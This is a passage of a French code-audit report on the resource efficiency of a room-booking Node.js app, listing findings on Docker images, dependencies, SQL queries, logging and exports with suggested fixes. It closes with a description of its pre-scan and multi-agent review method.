**Correction** : Streamer : db.each + écriture dans un fs.createWriteStream, compression via zlib.createGzip (ou archiver) en pipe, et res.sendFile / createReadStream pour le téléchargement. Purger les anciens exports.

<a id="green-03"></a>
### GREEN-03 — Image Docker node:latest, devDependencies et nodemon en production, pas de cache de couches

- **Sévérité** : 🟠 majeure
- **Emplacement(s)** : `Dockerfile`:1, `Dockerfile`:5, `Dockerfile`:8
- **Référence** : RGESN 5.x / GreenIT BP 'optimiser les images/builds'
- **Impact** : node:latest (~1 Go) au lieu d'une image alpine/slim (~150-200 Mo, soit environ -80 %), pas de .dockerignore (copie .git, .env, exports), COPY avant npm install (cache de couches inutilisé, réinstallation à chaque build), nodemon avec surveillance de fichiers en production, et nodemon (devDependency de fait) listé dans dependencies.

```
FROM node:latest / COPY . . / RUN npm install / CMD ["npm", "run", "dev"]
```

**Correction** : FROM node:20-alpine ; COPY package*.json ./ ; RUN npm ci --omit=dev ; COPY src ./src ; CMD ["node","src/server.js"] ; ajouter un .dockerignore (node_modules, .git, .env, exports, data) ; déplacer nodemon en devDependencies.

<a id="green-04"></a>
### GREEN-04 — lodash importé pour un seul _.sortBy

- **Sévérité** : 🟠 majeure
- **Emplacement(s)** : `src/routes/salles.js`:2, `src/routes/salles.js`:22, `package.json`:14
- **Référence** : RGESN 3.x / GreenIT BP 'limiter le nombre de dépendances'
- **Impact** : lodash 4.17.11 (~1,4 Mo installé, version avec CVE connues) pour un tri trivial. Gain ~1,4 Mo de dépendances.

```
const _ = require("lodash"); res.json(_.sortBy(salles, "nom"));
```

**Correction** : ORDER BY nom en SQL, ou salles.sort((a, b) => a.nom.localeCompare(b.nom)) ; retirer lodash de package.json.

<a id="green-05"></a>
### GREEN-05 — N+1 SQL sur la liste des salles, sans pagination ni cache

- **Sévérité** : 🟠 majeure
- **Emplacement(s)** : `src/routes/salles.js`:9, `src/routes/salles.js`:14
- **Référence** : RGESN 7.x / GreenIT BP 'éviter les requêtes N+1'
- **Impact** : 1 + N requêtes par appel de GET /api/salles, et renvoi de l'historique complet des réservations de chaque salle (payload qui grossit indéfiniment). Aucun cache ni en-tête ETag/Cache-Control.

```
salles.forEach(function (salle) { db.all("SELECT * FROM reservations WHERE salle_id = " + salle.id, ...
```

**Correction** : Une seule requête (SELECT id, salle_id, debut, fin, statut FROM reservations WHERE salle_id IN (...) ou jointure), restreinte aux réservations à venir, avec pagination (LIMIT/OFFSET) et Cache-Control court.

<a id="green-06"></a>
### GREEN-06 — Limite de body de 50 Mo, compression HTTP absente

- **Sévérité** : 🟠 majeure
- **Emplacement(s)** : `src/server.js`:23, `src/server.js`:24
- **Référence** : RGESN 4.x / GreenIT BP 'compresser les ressources'
- **Impact** : Autorise des requêtes JSON de 50 Mo (parsing et mémoire inutiles) alors que les payloads réels (réservation, auth) font quelques centaines d'octets. Aucun middleware compression : les réponses JSON (listes de salles + réservations) partent non compressées (gain typique 70-80 %).

```
bodyParser.json({ limit: "50mb" }); bodyParser.urlencoded({ extended: true, limit: "50mb" })
```

**Correction** : express.json({ limit: "100kb" }) ; ajouter app.use(require("compression")()) (ou compression au niveau du reverse proxy).

<a id="green-07"></a>
### GREEN-07 — moment importé en entier pour quelques opérations de date

- **Sévérité** : 🟠 majeure
- **Emplacement(s)** : `src/jobs/rappels.js`:1, `src/routes/reservations.js`:2
- **Référence** : RGESN 3.x / GreenIT BP 'limiter le nombre de dépendances'
- **Impact** : moment (~290 Ko installé avec locales, en maintenance seulement) pour deux diff d'heures et un toISOString, remplaçables par Date natif (0 Ko). Gain estimé ~290 Ko sur l'image / le démarrage.

```
const moment = require("moment"); moment(resa.debut).diff(moment(), "hours"); moment(req.body.debut)...diff(debut, "hours")
```

**Correction** : const heures = (new Date(resa.debut) - Date.now()) / 36e5; const debut = new Date(req.body.debut); (fin - debut) / 36e5 > 72 ; debut.toISOString().

<a id="green-08"></a>
### GREEN-08 — SELECT * sur des tables entières ou avec colonnes inutiles

- **Sévérité** : 🟡 mineure
- **Emplacement(s)** : `src/jobs/rappels.js`:7, `src/jobs/rappels.js`:10, `src/routes/salles.js`:9, `src/routes/salles.js`:14, `src/routes/salles.js`:25, `src/routes/salles.js`:32, `src/routes/export.js`:16, `src/routes/reservations.js`:12, `src/routes/reservations.js`:37, `src/routes/auth.js`:29
- **Référence** : GreenIT BP 'limiter les données transférées'
- **Impact** : Colonnes inutiles transférées (ex. mot_de_passe haché dans auth, tous les champs pour un simple email dans le job). Aucun index défini sur salle_id, utilisateur_id, debut, ce qui rend les scans complets.

```
db.all("SELECT * FROM reservations" ...)
```

**Correction** : Lister les colonnes nécessaires ; ajouter CREATE INDEX idx_resa_salle ON reservations(salle_id) et sur utilisateur_id / (rappel_envoye, debut).

<a id="green-09"></a>
### GREEN-09 — Logs verbeux : morgan dev, console.log de données utilisateur, stack trace dans la réponse

- **Sévérité** : 🟡 mineure
- **Emplacement(s)** : `src/server.js`:22, `src/server.js`:41, `src/server.js`:47, `src/utils/mail.js`:20
- **Référence** : GreenIT BP 'limiter les logs'
- **Impact** : Une ligne de log par requête en format coloré dev, et dump JSON des comptes créés (données personnelles) : volume de logs et stockage inutiles ; la pile d'erreur alourdit aussi les réponses.

```
app.use(morgan("dev")); console.log("Nouveau compte :", JSON.stringify(utilisateur)); res.status(500).json({ erreur: err.message, pile: err.stack })
```

**Correction** : morgan("combined") conditionné par NODE_ENV (ou skip des 2xx), supprimer le console.log de mail.js, ne pas renvoyer err.stack.

<a id="green-10"></a>
### GREEN-10 — Dépendances inutilisées ou superflues

- **Sévérité** : 🟡 mineure
- **Emplacement(s)** : `package.json`:15, `package.json`:19, `package.json`:11
- **Référence** : RGESN 3.x
- **Impact** : request (déprécié, ~20 sous-dépendances) n'est utilisé nulle part ; body-parser est redondant avec express.json(). Poids d'installation et surface inutiles.

```
"request": "2.88.0" (aucun require dans src/), "body-parser": "1.18.2" (intégré à express.json), "nodemon": "2.0.2" en dependencies
```

**Correction** : npm uninstall request body-parser ; passer à express.json()/express.urlencoded() ; déplacer nodemon en devDependencies.

<a id="green-11"></a>
### GREEN-11 — Logo d'e-mail distant sans dimensions optimisées ni alt

- **Sévérité** : 🟡 mineure
- **Emplacement(s)** : `src/templates/confirmation.html`:10
- **Référence** : RGESN 4.x
- **Impact** : Logo PNG chargé à chaque ouverture de mail, taille inconnue (non présent dans le dépôt), sans attribut height ni alt ; l'absence de lazy-loading est sans objet en e-mail.

```
<img src="https://reservsalles.villebrune.example/img/logo-mairie.png" width="180">
```

**Correction** : Servir un logo optimisé (SVG ou PNG/WebP compressé < 10 Ko à 2x), avec height et alt.

<a id="green-12"></a>
### GREEN-12 — Fichiers d'export générés dans le dépôt et servis en listing statique

- **Sévérité** : 🟡 mineure
- **Emplacement(s)** : `src/server.js`:28
- **Référence** : RGESN 6.x
- **Impact** : Chaque export (CSV + ZIP) est conservé indéfiniment et téléchargeable sans Cache-Control maîtrisé ni purge : stockage cumulatif inutile.

```
app.use("/exports", express.static(...), serveIndex(...))
```

**Correction** : Supprimer les exports après téléchargement ou via une purge planifiée ; ne pas exposer le répertoire.

<details><summary>2 faux positifs du pré-scan écartés par l'agent</summary>

- `src/templates/confirmation.html` (img-no-lazy) : Image d'e-mail HTML : loading="lazy" n'a pas de sens dans un client de messagerie ; conservé seulement comme constat mineur d'optimisation du logo (GREEN-11).
- `src/routes/reservations.js` (select-star) : Lecture par id (table réduite, une ligne) : impact négligeable, regroupé dans GREEN-09.

</details>

## Méthodologie et traçabilité

1. **Pré-scan déterministe** (`tools/prescan.py`) : ~60 règles (regex, contrastes WCAG calculés, poids des assets, dépendances, secrets y compris dans l'historique git).
2. **3 agents Claude Code en parallèle**, un par axe (`prompts/`) : ils confirment ou écartent chaque piste en lisant le code, explorent le dépôt pour trouver le reste, attribuent sévérité, impact et correction.
3. **Validation** (`tools/render.py`) : chaque fichier et ligne cités sont vérifiés dans le dépôt ; repli sur le pré-scan si un agent échoue.

| Axe | Pistes pré-scan | Écartées | Constats | Emplacements vérifiés | Tours | Durée | Coût |
|---|---|---|---|---|---|---|---|
| ♿ Accessibilité | 6 | 3 | 7 | 8/8 | 4 | 29s | $0.15 |
| 🔒 Sécurité | 12 | 6 | 18 | 33/35 | 19 | 77s | $0.30 |
| 🌱 Green IT | 17 | 2 | 12 | 37/38 | 4 | 47s | $0.22 |

Sévérités : 🔴 critique (exploitable / bloquant) · 🟠 majeure (à corriger vite) · 🟡 mineure (bonne pratique).
Score par axe : donné par l'agent (0-100) ; à défaut 100 − 15×critique − 5×majeure − 1×mineure.
